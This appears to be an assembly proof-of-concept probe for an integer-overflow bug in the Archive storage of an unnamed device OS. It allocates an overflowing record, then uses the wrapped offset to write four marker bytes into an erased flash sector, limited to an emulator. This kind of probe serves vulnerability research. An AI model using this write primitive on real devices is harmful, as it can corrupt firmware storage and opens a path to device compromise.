/* Emulator-only probe: allocate an overflowing Archive record, then use its
 * wrapped data offset to write four marker bytes in an erased Archive sector.
 * Fresh provisioned OS 7.1.0.4421 only; the offset assumes header 0x00ffffd4.
 */
.syntax unified
.thumb
.section .text,"ax",%progbits
.global evo_entry
.type evo_entry,%function
.thumb_func
evo_entry:
    push {r4-r7,lr}
    sub sp,#28
    movs r4,#8
    str r4,[sp,#0]
    movs r4,#0
    str r4,[sp,#4]
    str r4,[sp,#8]
    str r4,[sp,#12]
    str r4,[sp,#16]
    str r4,[sp,#20]
    movs r0,#19
    adr r1,var_name
    movs r2,#14
    ldr r3,=0xfffffff0
    ldr r4,=0x0044bcc7
    blx r4
    cmp r0,#0
    bne wrap_failed

    adr r4,marker
    str r4,[sp,#0]
    movs r4,#4
    str r4,[sp,#4]
    movs r0,#19
    adr r1,var_name
    movs r2,#14
    ldr r3,=0xffff0024
    ldr r4,=0x0044bcbd
    blx r4
    cmp r0,#0
    bne wrap_failed
    movs r0,#85
    b wrap_done
wrap_failed:
    movs r0,#87
wrap_done:
    add sp,#28
    pop {r4-r7,pc}
.align 2
var_name:
    .hword 0xe800,0xe80b,0xe80b,0xe80e,0xe802,0xe401,0xe401
.align 2
marker:
    .ascii "EVOR"
